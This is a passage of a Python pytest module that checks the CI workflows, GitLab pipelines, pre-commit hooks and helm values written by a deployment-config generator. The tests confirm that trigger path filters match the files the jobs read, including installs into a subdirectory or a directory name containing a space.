    ("rule-packs/custom/**/*", "rule-packs/custom/deep/r.yaml", True),
)


def test_the_gitlab_glob_model_agrees_with_the_pinned_fnmatch_table() -> None:
    """⛔ The guard's own guard. `_gitlab_changes_matches` decides whether the
    issue-1473 ② assertions can see a miss at all, and it is a hand-written
    translator — so it gets pinned like any other derivation in this file.
    Loosening the bare `**` back to `.*` reds the `environments/**` row here
    before it can quietly re-green the assertions that consume it.
    """
    wrong = [
        (pattern, target, expected, _gitlab_changes_matches(pattern, target))
        for pattern, target, expected in _GITLAB_FNMATCH_CASES
        if _gitlab_changes_matches(pattern, target) is not expected
    ]
    assert not wrong, (
        "`_gitlab_changes_matches` disagrees with the measured Ruby table "
        f"(pattern, target, expected, got): {wrong}"
    )


def test_the_gitlab_glob_model_agrees_with_rubys_own_fnmatch() -> None:
    """⛔ And the TABLE's guard — re-derived from the real interpreter.

    A pinned table is a transcription, and a wrong transcription is exactly how
    the `.*` model survived: it was written from the documentation. When `ruby`
    is on the host the expectations above are recomputed rather than trusted.

    ⚠️ `skipif` when no `ruby` — nothing in this repo's CI installs one, so the
    table remains the enforced contract and this is the cross-check that keeps
    it honest on hosts that can run it.
    """
    if not shutil.which("ruby"):
        pytest.skip("no ruby on this host; the pinned table is the contract")
    script = (
        "flags = File::FNM_PATHNAME | File::FNM_DOTMATCH | File::FNM_EXTGLOB\n"
        "ARGF.each_line do |line|\n"
        "  p, t = line.chomp.split(\"\\t\", 2)\n"
        "  puts File.fnmatch(p, t, flags) ? \"true\" : \"false\"\n"
        "end\n"
    )
    stdin = "".join(f"{p}\t{t}\n" for p, t, _ in _GITLAB_FNMATCH_CASES)
    proc = subprocess.run(
        ["ruby", "-e", script], input=stdin, capture_output=True, text=True,
        encoding="utf-8", errors="replace", timeout=60,
    )
    assert proc.returncode == 0, (
        f"ruby exited {proc.returncode}: {proc.stderr}")
    got = [ln == "true" for ln in proc.stdout.split()]
    assert len(got) == len(_GITLAB_FNMATCH_CASES), (
        f"ruby answered {len(got)} of {len(_GITLAB_FNMATCH_CASES)} cases: "
        f"{proc.stdout!r}"
    )
    mismatched = [
        (p, t, expected, actual)
        for (p, t, expected), actual in zip(_GITLAB_FNMATCH_CASES, got)
        if expected is not actual
    ]
    assert not mismatched, (
        "the pinned table disagrees with this host's ruby "
        f"(pattern, target, pinned, ruby): {mismatched}"
    )


def _gh_trigger_paths(workflow: dict) -> list[str]:
    """Every `paths:` entry across the workflow's events, flattened."""
    on = workflow.get("on") or workflow[True]
    out: list[str] = []
    for cfg in on.values():
        if isinstance(cfg, dict):
            out.extend(cfg.get("paths") or [])
    return out


def _gl_change_paths(pipeline: dict) -> list[str]:
    """Every `rules: - changes:` entry across the pipeline's jobs, flattened."""
    out: list[str] = []
    for job in _gitlab_jobs(pipeline).values():
        for entry in job.get("rules") or []:
            if not isinstance(entry, dict):
                continue
            changes = entry.get("changes")
            if isinstance(changes, dict):      # long form {paths:, compare_to:}
                changes = changes.get("paths")
            out.extend(changes or [])
    return out


def _paths_the_artifact_names(ci_file: Path) -> list[str]:
    """Concrete (glob-free) repo-root paths a generated CI file names.

    Read through `_init_summary._root_relative_ci_paths` — the generator's OWN extractor,
    the one the subdirectory remediation summary is derived from — so this guard
    cannot disagree with the tool about what counts as a path. Globbed entries
    are the trigger face itself and are dropped here; what is left is what some
    job or variable actually names: `CONFIG_DIR: conf.d`, `kustomize build
    kustomize/overlays/prod`, `helm … -f environments/prod/values.yaml`,
    `da-tools lint rule-packs/custom/`.
    """
    entries = _init_summary._root_relative_ci_paths(ci_file)
    concrete = [e.rstrip("/") for e in entries if "*" not in e]
    return sorted(dict.fromkeys(c for c in concrete if c))


def _probes_for(named: str) -> tuple[str, ...]:
    """The changed-file paths that would have to match for `named` to be seen.

    ⛔ Two probes, and no attempt to guess file-vs-directory from the spelling.
    `conf.d` is a directory and `environments/prod/values.yaml` is a file; a
    suffix heuristic would have to decide, and getting it wrong would silently
    weaken the guard. Requiring EITHER probe to match covers both shapes, and
    it is not the weaker reading where it counts: if the tree is absent from
    the filter, neither probe matches.
    """
    return (named, f"{named}/da-trigger-probe.yaml")


@pytest.mark.parametrize("ci,deploy", GH_COMBOS)
def test_the_github_filter_matches_every_path_the_workflow_reads(
    generated, ci, deploy
) -> None:
    """⛔ issue 1473 ②, as behaviour: a read path outside `on.paths` is invisible.

    The generated `apply` step reads `environments/prod/values.yaml` in helm
    mode, and the filter named no `environments/**` — so the customer's edit to
    the ONE file carrying their non-threshold deploy config created no job at
    all and the pull request was green. Graded by matching the filter against
    the paths the artifact itself names, so a future deploy branch that starts
    reading a new tree reds here instead of shipping an inert trigger.
    """
    path = generated[(ci, deploy)] / _GH_WORKFLOW
    workflow = yaml.safe_load(path.read_text(encoding="utf-8"))
    filters = _gh_trigger_paths(workflow)
    assert filters, "the generated workflow declares no `paths:` filter at all"

    named = _paths_the_artifact_names(path)
    assert named, (
        "no concrete repo path extracted from the workflow — this assertion "
        "would be vacuous. `_init_summary._root_relative_ci_paths` is the extractor; check "
        "it before relaxing anything here."
    )
    unmatched = [
        n for n in named
        if not any(_gha_path_matches(f, probe)
                   for probe in _probes_for(n) for f in filters)
    ]
    assert not unmatched, (
        f"--deploy {deploy}: the workflow READS {unmatched} but `on.paths` "
        f"({filters}) matches none of them. Editing one of those files creates "
        "no job, so the pull request is green having validated nothing — issue "
        "1473 ②, which is issue 1357's failure shape on the trigger."
    )


@pytest.mark.parametrize("ci,deploy", GH_COMBOS)
def test_no_github_filter_entry_watches_a_tree_that_is_never_there(
    generated, ci, deploy
) -> None:
    """⛔ issue 1473 ①, as behaviour: every entry must have something to match.

    `kustomize/**` shipped under all three `--deploy` values while helm and
    argocd write no `kustomize/` tree — an entry that can never fire, and one
    that told a helm reader their mode was kustomize-related. An entry earns its
    place by the tree being WRITTEN by this run or NAMED by a job; nothing else
    counts. (GitOps Native Mode used to write `kustomize/overlays/gitops/` under
    every `--deploy`; it is refused since #1349.)
    """
    root = generated[(ci, deploy)]
    path = root / _GH_WORKFLOW
    workflow = yaml.safe_load(path.read_text(encoding="utf-8"))
    written = {
        f.relative_to(root).as_posix().split("/")[0]
        for f in root.rglob("*") if f.is_file()
    }
    named = {n.split("/")[0] for n in _paths_the_artifact_names(path)}
    dead = sorted(
        {e for e in _gh_trigger_paths(workflow)
         if e.split("/")[0] not in written | named}
    )
    assert not dead, (
        f"--deploy {deploy}: `on.paths` lists {dead}, whose top-level tree is "
        f"neither written by this run ({sorted(written)}) nor named by any job "
        f"({sorted(named)}). A filter entry that can never match is issue "
        "1473 ①: pure noise, and it misleads the reader about what this mode "
        "deploys with."
    )


@pytest.mark.parametrize("ci,deploy", GL_COMBOS)
def test_the_gitlab_changes_match_every_path_the_pipeline_reads(
    generated, ci, deploy
) -> None:
    """⛔ issue 1473 ②, on the other leg — and here a miss is even quieter.

    GitLab creates no job when nothing matches, and a merge request with no
    jobs is green. The helm apply stage reads `environments/prod/values.yaml`
    and no `changes:` entry named it.
    """
    path = generated[(ci, deploy)] / _GL_PIPELINE
    pipeline = yaml.safe_load(path.read_text(encoding="utf-8"))
    changes = _gl_change_paths(pipeline)
    assert changes, "the generated pipeline declares no `changes:` at all"

    named = _paths_the_artifact_names(path)
    assert named, (
        "no concrete repo path extracted from the pipeline — this assertion "
        "would be vacuous."
    )
    unmatched = [
        n for n in named
        if not any(_gitlab_changes_matches(c, probe)
                   for probe in _probes_for(n) for c in changes)
    ]
    assert not unmatched, (
        f"--deploy {deploy}: the pipeline READS {unmatched} but no `changes:` "
        f"entry ({changes}) matches them. GitLab then creates no job, and a "
        "merge request with no jobs is green."
    )


@pytest.mark.parametrize("ci,deploy", GL_COMBOS)
def test_no_gitlab_changes_entry_watches_a_tree_that_is_never_there(
    generated, ci, deploy
) -> None:
    """⛔ issue 1473 ①, on the other leg. Same justification rule as GitHub."""
    root = generated[(ci, deploy)]
    path = root / _GL_PIPELINE
    pipeline = yaml.safe_load(path.read_text(encoding="utf-8"))
    written = {
        f.relative_to(root).as_posix().split("/")[0]
        for f in root.rglob("*") if f.is_file()
    }
    named = {n.split("/")[0] for n in _paths_the_artifact_names(path)}
    dead = sorted(
        {e for e in _gl_change_paths(pipeline)
         if e.split("/")[0] not in written | named}
    )
    assert not dead, (
        f"--deploy {deploy}: `changes:` lists {dead}, whose top-level tree is "
        f"neither written by this run ({sorted(written)}) nor named by any job "
        f"({sorted(named)})."
    )



def test_the_trigger_tree_pins_cover_every_deploy_method() -> None:
    """⛔ Anti-vacuity floor, keyed off the parser rather than off the pin.

    `_CLI_TRIGGER_TREES` is consumed by `[deploy]` lookup, so a fourth deploy
    method would raise rather than silently skip — but the GitLab pin is built
    from the same table, and a table that drifted out of step with the CLI is
    the silent-retirement shape this file keeps meeting. Keying the floor off
    `DEPLOY_CHOICES` forces a decision about a new mode's trigger trees.
    """
    assert set(_CLI_TRIGGER_TREES) == set(DEPLOY_CHOICES), (
        f"_CLI_TRIGGER_TREES pins {sorted(_CLI_TRIGGER_TREES)} but the CLI "
        f"offers {sorted(DEPLOY_CHOICES)}."
    )
    for deploy, trees in _CLI_TRIGGER_TREES.items():
        assert trees == tuple(sorted(trees)), (
            f"{deploy}: trees must be pinned in sorted order, because the "
            f"generator emits them sorted — got {trees}."
        )
        assert set(trees) <= set(_init_summary._GENERATED_TREES), (
            f"{deploy}: {sorted(set(trees) - set(_init_summary._GENERATED_TREES))} is not "
            "in `_init_summary._GENERATED_TREES`, so the subdirectory remediation summary "
            "cannot recognise it inside a shell body and would omit it."
        )


# ============================================================
# ── 5c. The helm values skeleton (#1454 B) ──
# ============================================================
#
# ⛔ Both apply stages passed `-f environments/prod/values.yaml` while no code
# path created it, so `--deploy helm`'s first manual deploy died on `no such
# file or directory`. `init` now writes a skeleton, and the skeleton is where
# the interesting failure modes live rather than in its existence:
#   * it must not carry `thresholdConfig.defaults` — the exporter builds the
#     platform's calibrated numbers in and a values-file copy pins them,
#     silently reverting a later recalibration. The platform hit that
#     (mysql_cpu 80→30) and left the warning in its own
#     `environments/local/threshold-exporter.yaml`;
#   * its commented block is an INSTRUCTION ("delete `# ` from each line"), and
#     an instruction nothing executes is prose. The test below executes it.
#
# ⛔ NOT a render: no `helm` in this environment, so nothing here proves the
# chart accepts the file. The closest available property is asserted instead —
# every key it sets exists in the chart's own `values.yaml`. Since #2932 the
# customer's apply pulls `oci://ghcr.io/vencil/charts/threshold-exporter
# --version <Chart.yaml version>`, i.e. the chart in THIS repo at generation
# time; a customer who later moves `--version` is outside what this sees.

_HELM_VALUES = Path("environments") / "prod" / "values.yaml"


@pytest.mark.parametrize("ci,deploy", MATRIX)
def test_the_helm_values_file_exists_under_either_deploy(
    generated, ci, deploy
) -> None:
    """⛔ issue 1454 B. Written for `--deploy helm` because the helm apply step
    is what reads it. #4477 (ADR-207): `--deploy kustomize` reads it too — the
    shard names change with conf.d, so its apply stage upgrades the chart with
    this file and `kustomize/base/rendered/values.yaml`. A values file no job
    reads would be the dead artifact issue 1473 ① is about; this one is read
    by the apply stage of both legs (`_EXPECTED_GH_APPLY` / `_EXPECTED_GL_APPLY`).
    """
    path = generated[(ci, deploy)] / _HELM_VALUES
    assert path.is_file(), (
        f"--deploy {deploy} wrote no {_HELM_VALUES.as_posix()}, but both apply "
        "stages pass it to `helm upgrade -f`. That is issue 1454 B."
    )


def test_the_helm_values_file_carries_no_tenant_config(generated) -> None:
    """⛔ #4477: the ABSENCE is the contract, so it is pinned like a presence.

    The helm apply passes the values file `da-tools guard confd-split` wrote
    (`thresholdConfig.configMaps`) after this one; the chart renders no
    ConfigMap of its own and its values schema refuses `thresholdConfig.tenants`
    and `defaults`. conf.d/ is the one place tenant config lives.
    """
    text = (generated[("both", "helm")] / _HELM_VALUES).read_text(encoding="utf-8")
    doc = yaml.safe_load(text)
    # An empty MAPPING, not an empty document: `helm -f` reads it as no values.
    assert doc == {}, (
        f"the values file sets {doc!r}; it is meant to carry no values until "
        "the customer adds non-tenant chart settings."
    )
    # The prose must not tell the customer to put tenants here — what the
    # previous skeleton did.
    assert "TO FILL IN" not in text and "conf.d/" in text, (
        "the values file no longer points the customer at conf.d/ for tenant "
        "config, or still carries the old fill-in instruction"
    )


_HELM = shutil.which("helm")
_CHART_DIR = _REPO_ROOT / "helm" / "threshold-exporter"


def _da_guard_binary() -> str | None:
    path = os.environ.get("DA_GUARD_BINARY") or shutil.which("da-guard")
    return path if path and Path(path).is_file() else None


@pytest.mark.needs_helm
def test_the_helm_apply_inputs_render_a_chart_that_mounts_the_shards(
    generated, tmp_path,
) -> None:
    """⛔ #4477 end to end, without a cluster: what the helm apply stage feeds
    `helm upgrade` makes THIS repo's chart mount every shard the split wrote,
    and render no ConfigMap of its own.

    Runs the split on the generated conf.d with the da-guard binary (the same
    subcommand the pipeline runs in DA_TOOLS_IMAGE), then `helm template`
    with both `-f` files in the pipeline's order.

    ⚠️ Boundary: the pipeline pulls the PUBLISHED chart at
    THRESHOLD_EXPORTER_CHART_VERSION; this renders the chart in this repo.
    The apply stage's own probe is what refuses a published chart that
    does not mount the list (test below).
    """
    guard = _da_guard_binary()
    if guard is None:
        pytest.skip("no da-guard binary (DA_GUARD_BINARY / PATH)")
    root = generated[("both", "helm")]
    out = tmp_path / "shards"
    split = subprocess.run(
        [guard, "confd-split", "--config-dir", str(root / "conf.d"),
         "--out-dir", str(out), "--namespace", "monitoring"],
        capture_output=True, text=True, encoding="utf-8", timeout=120)
    assert split.returncode == 0, split.stderr
    names = yaml.safe_load((out / "values.yaml").read_text(encoding="utf-8"))[
        "thresholdConfig"]["configMaps"]
    assert names, "the split listed no shard"
    rendered = _helm_cli.render(
        _CHART_DIR, "-n", "monitoring", "-f", str(root / _HELM_VALUES),
        "-f", str(out / "values.yaml"), release="threshold-exporter")
    assert rendered.returncode == 0, rendered.stderr
    docs = [d for d in yaml.safe_load_all(rendered.stdout) if isinstance(d, dict)]
    assert not [d for d in docs if d.get("kind") == "ConfigMap"
                and d["metadata"]["name"] == "threshold-config"], (
        "the chart still renders its own threshold-config ConfigMap")
    deploy = next(d for d in docs if d.get("kind") == "Deployment")
    # Only the conf.d volume: the shard-owner token volume also projects
    # a configMap (kube-root-ca.crt), which is not a shard.
    mounted = [
        src["configMap"]["name"]
        for vol in deploy["spec"]["template"]["spec"]["volumes"]
        if vol["name"] == "config"
        for src in (vol.get("projected") or {}).get("sources", [])
        if "configMap" in src
    ]
    assert mounted == names, (
        f"the Deployment mounts {mounted}, the split listed {names}")


def test_the_too_old_check_matches_what_an_old_dispatcher_prints(
    monkeypatch, capsys,
):
    """The split's too-old check greps for the message a da-tools without
    `confd-split` prints, so that message is taken from the real dispatcher
    with `confd-split` removed — not re-typed. The dispatcher localizes it
    from DA_LANG / LC_ALL / LANG, which is why the generated commands pin
    DA_LANG=en: under a zh locale the English text never appears.
    """
    import dataclasses
    sys.path.insert(0, str(_REPO_ROOT / "scripts" / "tools"))
    import guard_dispatch
    gone = {"confd-split"}
    old = dataclasses.replace(
        guard_dispatch._DISPATCHER,
        subcommands=set(guard_dispatch._DISPATCHER.subcommands) - gone,
        forwarded_subcommands=frozenset(
            guard_dispatch._DISPATCHER.forwarded_subcommands) - gone,
    )
    for var in ("DA_LANG", "LC_ALL", "LANG"):
        monkeypatch.delenv(var, raising=False)
    monkeypatch.setenv("LANG", "zh_TW.UTF-8")
    monkeypatch.setenv("DA_LANG", "en")
    assert old.dispatch(["confd-split", "--config-dir", "x"]) == 2
    assert _init_ci_common._SPLIT_UNKNOWN in capsys.readouterr().err
    monkeypatch.delenv("DA_LANG")
    old.dispatch(["confd-split", "--config-dir", "x"])
    assert _init_ci_common._SPLIT_UNKNOWN not in capsys.readouterr().err, (
        "the dispatcher no longer localizes this message; DA_LANG=en on the "
        "generated split commands can go")
    for gen, marker in ((_init_ci_github._gen_github_actions, "docker run --rm --user"),
                        (_init_ci_gitlab._gen_gitlab_ci, "da-tools guard confd-split")):
        text = gen("monitoring", "ghcr.io/vencil/da-tools:v2.9.0", "helm")
        runs = [ln for ln in text.splitlines() if marker in ln]
        assert runs and all("DA_LANG=en" in ln for ln in runs), (gen, runs)


@pytest.mark.needs_helm
@pytest.mark.skipif(shutil.which("sh") is None, reason="no sh")
@pytest.mark.parametrize("chart_ref,mounts", [
    ("HEAD", True),
    # The published 2.9.0: no values schema, no configMaps (measured with
    # `git cat-file -e` / `git grep` on the exporter/v2.9.0 tag).
    ("exporter/v2.9.0", False),
])
def test_the_chart_probe_refuses_a_chart_that_ignores_the_list(
    tmp_path, chart_ref, mounts,
) -> None:
    """⛔ #4477: the apply stage's probe, executed. A chart that predates
    `thresholdConfig.configMaps` ignores the list and renders its own
    ConfigMap from `thresholdConfig.tenants`, which the generated values file
    no longer fills — every tenant would silently lose its thresholds. The
    probe must pass this repo's chart and refuse the published 2.9.0.

    A `helm` shim on PATH maps the pinned OCI reference to a local checkout
    of that chart and calls the real helm, so the probe text runs unchanged.
    """
    chart = tmp_path / "chart"
    archive = subprocess.run(
        ["git", "-C", str(_REPO_ROOT), "archive", "--format=tar", chart_ref,
         "helm/threshold-exporter"], capture_output=True, timeout=60)
    if archive.returncode != 0:
        pytest.skip(f"{chart_ref} is not in this clone (shallow?): "
                    f"{archive.stderr.decode(errors='replace')[:200]}")
    chart.mkdir()
    subprocess.run(["tar", "-x", "-C", str(chart)], input=archive.stdout,
                   check=True, timeout=60)
    chart_dir = chart / "helm" / "threshold-exporter"
    shim_dir = tmp_path / "bin"
    shim_dir.mkdir()
    shim = shim_dir / "helm"
    shim.write_text(
        "#!/bin/sh\n"
        'for a; do shift; case "$a" in '
        f'{_init_pins.THRESHOLD_EXPORTER_CHART}) set -- "$@" "{chart_dir}" ;; '
        '--version) skip=1; continue ;; '
        '*) if [ -n "$skip" ]; then skip=; continue; fi; set -- "$@" "$a" ;; esac; done\n'
        f'exec "{_HELM}" "$@"\n', encoding="utf-8")
    shim.chmod(0o755)
    script = _init_ci_common._chart_probe_lines("", github=False)
    env = {**os.environ, "PATH": f"{shim_dir}{os.pathsep}{os.environ['PATH']}",
           "MONITORING_NS": "monitoring"}
    proc = subprocess.run(["sh", "-c", "set -e\n" + script], env=env,
                          capture_output=True, text=True, encoding="utf-8", timeout=120)
    if mounts:
        assert proc.returncode == 0, proc.stderr
    else:
        assert proc.returncode == 1, (proc.returncode, proc.stderr)
        assert "does not mount thresholdConfig.configMaps" in proc.stderr, proc.stderr


# ============================================================
# ── 5d. The subdirectory axis: --ci × --deploy × -o <subdir> (#1454 C) ──
# ============================================================
#
# ⛔ The axis the ticket asks for, and it exists because the previous state was
# "the tool WARNS": `-o alerting/` wrote content that still named `conf.d/**`,
# `CONFIG_DIR: conf.d`, `/src/conf.d` and the apply stage's own paths, all of
# which both platforms resolve from the repository root. A customer who
# prefixed exactly what the summary printed got CI running and a commit-time
# hook that stayed `Skipped` forever, because that artifact was not on the list.
#
# ⛔ Graded the same way section 5b grades the root install: by matching the
# generated FILTER against the paths that really exist, not by comparing path
# strings. The offset only counts if a real file under `alerting/` matches.

_SUBDIR = "alerting"


@pytest.fixture(scope="module")
def generated_subdir(tmp_path_factory) -> dict[tuple[str, str], Path]:
    """`run_init` into `<repo>/alerting` once per combination.

    ⛔ A real `.git` above the output directory, because that is what
    `_enclosing_repo_root` keys on and therefore what makes the offset
    non-empty. A bare tmp dir would exercise the root-install path and the whole
    section would be vacuous.
    """
    out: dict[tuple[str, str], Path] = {}
    for ci, deploy in MATRIX:
        repo = tmp_path_factory.mktemp(f"subdir-{ci}-{deploy}")
        (repo / ".git").mkdir()
        target = repo / _SUBDIR
        target.mkdir()
        _init_generate.run_init(
            {
                "ci": ci,
                "deploy": deploy,
                "rule_packs": ["mariadb"],
                "tenants": ["db-a"],
                "namespace": "monitoring",
                "da_tools_image": _init_pins.DA_TOOLS_IMAGE,
            },
            str(target),
        )
        out[(ci, deploy)] = target
    return out


def _real_repo_paths(target: Path) -> list[str]:
    """Every file this run wrote, as the repository root sees it."""
    repo_root = target.parent
    return sorted(
        f.relative_to(repo_root).as_posix()
        for f in target.rglob("*") if f.is_file()
    )


def _watchable(paths: list[str]) -> list[str]:
    """The written files a trigger filter is supposed to see.

    The CI files themselves and the `.da-init.yaml` marker are deliberately
    excluded: no generated filter claims to watch them, so demanding a match
    would be asserting a promise nobody made.
    """
    skip = (
        f"{_SUBDIR}/{_GH_WORKFLOW.as_posix()}",
        f"{_SUBDIR}/{_GL_PIPELINE.as_posix()}",
        f"{_SUBDIR}/.gitlab-ci.yml",
        f"{_SUBDIR}/.pre-commit-config.da.yaml",
        f"{_SUBDIR}/.da-init.yaml",
    )
    return [p for p in paths if p not in skip and not p.endswith("README.md")]


@pytest.mark.parametrize("ci,deploy", GH_COMBOS)
def test_the_github_filter_matches_the_real_files_under_a_subdirectory(
    generated_subdir, ci, deploy
) -> None:
    """⛔ issue 1454 C on the GitHub leg, as behaviour.

    `on.paths` is matched against repository-root-relative changed-file paths.
    Before the fix this filter said `conf.d/**` while the files were at
    `alerting/conf.d/…`, so no job was ever created and the pull request was
    green having validated nothing — issue 1357's outcome reached by obeying
    this tool's own remedy.
    """
    target = generated_subdir[(ci, deploy)]
    workflow = load_workflow(target / _GH_WORKFLOW)
    filters = _gh_trigger_paths(workflow)
    assert filters, "the generated workflow declares no `paths:` filter"
    real = _watchable(_real_repo_paths(target))
    assert real, "no watchable file was written — this assertion would be vacuous"
    unmatched = [
        f for f in real if not any(_gha_path_matches(p, f) for p in filters)
    ]
    assert not unmatched, (
        f"--ci {ci} --deploy {deploy} into {_SUBDIR}/: `on.paths` ({filters}) "
        f"matches none of {unmatched}, which this run actually wrote. No job is "
        "created for an edit to those files."
    )


@pytest.mark.parametrize("ci,deploy", GL_COMBOS)
def test_the_gitlab_changes_match_the_real_files_under_a_subdirectory(
    generated_subdir, ci, deploy
) -> None:
    """⛔ issue 1454 C on the GitLab leg. GitLab's docs say it of both keys this
    pipeline gates on: "Paths are relative to the project directory
    (`$CI_PROJECT_DIR`)". A miss creates no job, and a merge request with no
    jobs is green.
    """
    target = generated_subdir[(ci, deploy)]
    pipeline = yaml.safe_load(
        (target / _GL_PIPELINE).read_text(encoding="utf-8"))
    changes = _gl_change_paths(pipeline)
    assert changes, "the generated pipeline declares no `changes:` at all"
    real = _watchable(_real_repo_paths(target))
    assert real, "no watchable file was written — this assertion would be vacuous"
    unmatched = [
        f for f in real
        if not any(_gitlab_changes_matches(c, f) for c in changes)
    ]
    assert not unmatched, (
        f"--ci {ci} --deploy {deploy} into {_SUBDIR}/: no `changes:` entry "
        f"({changes}) matches {unmatched}, which this run actually wrote."
    )


@pytest.mark.parametrize("ci,deploy", MATRIX)
def test_the_precommit_hook_matches_the_real_files_under_a_subdirectory(
    generated_subdir, ci, deploy
) -> None:
    """⛔ THE artifact the old subdirectory remedy forgot.

    `files:` is a regex matched against repository-root-relative paths, so
    `^conf\\.d/` matched nothing under `alerting/` — and because this file was
    not in the printed list, a customer who followed the remedy exactly got CI
    running and a hook that reported `Skipped` at rc 0 on every commit. Graded
    against a tenant file that really exists.

    ⚠️ The `--config-dir` half is checked for its /src prefix only. Proving the
    container really finds the directory needs a `docker run`, and there is no
    registry egress here; `_init_precommit._PRECOMMIT_REPO_MOUNT` records where pre-commit's
    own docker language mounts the repo.
    """
    target = generated_subdir[(ci, deploy)]
    doc = yaml.safe_load(
        (target / ".pre-commit-config.da.yaml").read_text(encoding="utf-8"))
    tenant_files = [
        f for f in _real_repo_paths(target)
        if f.startswith(f"{_SUBDIR}/conf.d/") and f.endswith(".yaml")
    ]
    assert tenant_files, "no tenant config was written under the subdirectory"
    hooks = [h for entry in doc["repos"] for h in entry["hooks"]]
    assert hooks, "the generated pre-commit snippet declares no hook"
    for hook in hooks:
        # A hook that runs on every commit (#4477's da-render-shards) has no
        # filter to miss these files; its --config-dir is still checked below.
        regex = None if hook.get("always_run") is True else hook["files"]
        unmatched = [f for f in tenant_files if regex and not re.search(regex, f)]
        assert not unmatched, (
            f"hook {hook['id']!r} filters on {regex!r}, which matches none of "
            f"{unmatched} — the files this run wrote. pre-commit would report "
            "`Skipped` at rc 0 on every commit that touches them."
        )
        # ⛔ `shlex`, not `.split()`. pre-commit tokenises `entry` with shlex
        # (`pre_commit/lang_base.py`), and the path is QUOTED so a directory
        # with a space survives as one argument — a `.split()` here would read
        # the quotes as part of the value and grade the wrong string.
        tokens = shlex.split(hook["entry"])
        idx = tokens.index("--config-dir")
        config_dir = tokens[idx + 1]
        assert config_dir == (
            f"{_init_precommit._PRECOMMIT_REPO_MOUNT}/{_SUBDIR}/conf.d"), (
            f"hook {hook['id']!r} points `--config-dir` at {config_dir!r}; "
            f"pre-commit mounts the repository root at "
            f"{_init_precommit._PRECOMMIT_REPO_MOUNT!r}, so the config directory of a "
            f"{_SUBDIR}/ install is "
            f"{_init_precommit._PRECOMMIT_REPO_MOUNT}/{_SUBDIR}/conf.d."
        )


@pytest.mark.parametrize("ci,deploy", MATRIX)
def test_no_generated_path_is_left_root_relative_under_a_subdirectory(
    generated_subdir, ci, deploy
) -> None:
    """⛔ The catch-all, so a NEW site cannot arrive un-offset unnoticed.

    Derived from `_init_summary._root_relative_ci_paths` / `ip._precommit_root_relative_
    paths` — the generator's own extractors, the ones the summary step reports
    from — rather than from a list of sites written here. A future filter, mount
    or apply path that forgets `_offset_path` shows up here whatever it is
    called.
    """
    target = generated_subdir[(ci, deploy)]
    faces: list[tuple[str, list[str]]] = []
    if ci in _EMITS_GITHUB:
        faces.append((_GH_WORKFLOW.as_posix(), _init_summary._root_relative_ci_paths(
            target / _GH_WORKFLOW, _SUBDIR)))
    if ci in _EMITS_GITLAB:
        faces.append((_GL_PIPELINE.as_posix(), _init_summary._root_relative_ci_paths(
            target / _GL_PIPELINE, _SUBDIR)))
    faces.append((".pre-commit-config.da.yaml",
                  _init_summary._precommit_root_relative_paths(
                      target / ".pre-commit-config.da.yaml")))
    for name, values in faces:
        assert values, (
            f"{name}: the extractor found no repo-relative path, so this "
            "assertion would be vacuous. Check the extractor before relaxing "
            "anything here."
        )
        stale = [v for v in values if not v.startswith(f"{_SUBDIR}/")]
        assert not stale, (
            f"--ci {ci} --deploy {deploy}: {name} still names {stale} relative "
            f"to the repository root, but this run wrote into {_SUBDIR}/."
        )


# ============================================================
# ── 5e. An offset with a space in it (CodeRabbit on PR 1925) ──
# ============================================================
#
# ⛔ `_offset_path` inserts the offset verbatim, and three different tokenizers
# then read the result: the shell inside a GitHub `run:`, the shell inside a
# GitLab `script:`, and `shlex` inside a pre-commit `entry`. An output directory
# with a space — `-o "alerting app/"`, which `run_init` accepts — therefore used
# to become TWO arguments, so `helm -f` got `alerting`, `kustomize build` got
# `alerting`, and the pre-commit hook pointed `--config-dir` at `/src/alerting`.
# Every one of those is a wrong path that the tool reports no error for.
#
# ⛔ Graded by re-tokenising the generated lines, not by looking for quotes:
# "there is a `"` in the string" is satisfied by a quote in the wrong place.
# ⚠️ Measured on the artifact only. Whether a real runner's shell agrees is not
# checked here — there is no runner — but `shlex` implements POSIX word
# splitting, which is the rule both `run:` and `script:` bodies are read under.

_SPACED_SUBDIR = "alerting app"


@pytest.fixture(scope="module")
def generated_spaced(tmp_path_factory) -> dict[str, Path]:
    """`run_init` into `<repo>/alerting app` once per `--deploy`."""
    out: dict[str, Path] = {}
    for deploy in DEPLOY_CHOICES:
        repo = tmp_path_factory.mktemp(f"spaced-{deploy}")
        (repo / ".git").mkdir()
        target = repo / _SPACED_SUBDIR
        target.mkdir()
        _init_generate.run_init(
            {
                "ci": "both",
                "deploy": deploy,
                "rule_packs": ["mariadb"],
                "tenants": ["db-a"],
                "namespace": "monitoring",
                "da_tools_image": _init_pins.DA_TOOLS_IMAGE,
            },
            str(target),
        )
        out[deploy] = target
    return out


def _shell_lines(doc) -> list[str]:
    """Every command line out of every shell-bearing key, comments dropped."""
    lines: list[str] = []

    def walk(node):
        if isinstance(node, dict):
            for key, value in node.items():
                if key in ("run", "script", "before_script", "after_script"):
                    body = value if isinstance(value, list) else [value]
                    for chunk in body:
                        if isinstance(chunk, str):
                            lines.extend(
                                ln.strip() for ln in chunk.splitlines()
                                if ln.strip()
                                and not ln.strip().startswith("#")
                            )
                else:
                    walk(value)
        elif isinstance(node, list):
            for item in node:
                walk(item)

    walk(doc)
    return lines


@pytest.mark.parametrize("deploy", DEPLOY_CHOICES)
def test_a_spaced_offset_survives_shell_tokenisation(
    generated_spaced, deploy
) -> None:
    """⛔ No generated shell line may split the offset into two arguments.

    A line is graded by tokenising it the way the shell does and demanding that
    every token MENTIONING the offset mentions the whole of it. A split leaves a
    token carrying only the first word — and it can carry a prefix too
    (`${{ github.workspace }}/alerting`), which is why the criterion is
    "mentions the first word without the whole offset" rather than "equals the
    first word". ⛔ That weaker form is what this test shipped with first, and
    the docker-mount mutant walked straight through it: `-v GHEXPR/alerting` is
    not equal to `alerting`, so the split went unreported. Found by running the
    mutant, not by reading the assertion.
    """
    target = generated_spaced[deploy]
    first_word = _SPACED_SUBDIR.split()[0]
    for rel in (_GH_WORKFLOW, _GL_PIPELINE):
        doc = yaml.safe_load((target / rel).read_text(encoding="utf-8"))
        candidates = [ln for ln in _shell_lines(doc) if _SPACED_SUBDIR in ln]
        assert candidates, (
            f"{rel}: no shell line names {_SPACED_SUBDIR!r}, so this assertion "
            "would be vacuous. Check the offset reached the artifact at all."
        )
        for line in candidates:
            # `${{ ... }}` is GitHub template syntax, not shell; blank it out so
            # shlex does not choke on the braces while still measuring the rest.
            probe = re.sub(r"\$\{\{[^}]*\}\}", "GHEXPR", line).rstrip("\\").strip()
            try:
                tokens = shlex.split(probe)
            except ValueError as exc:                        # pragma: no cover
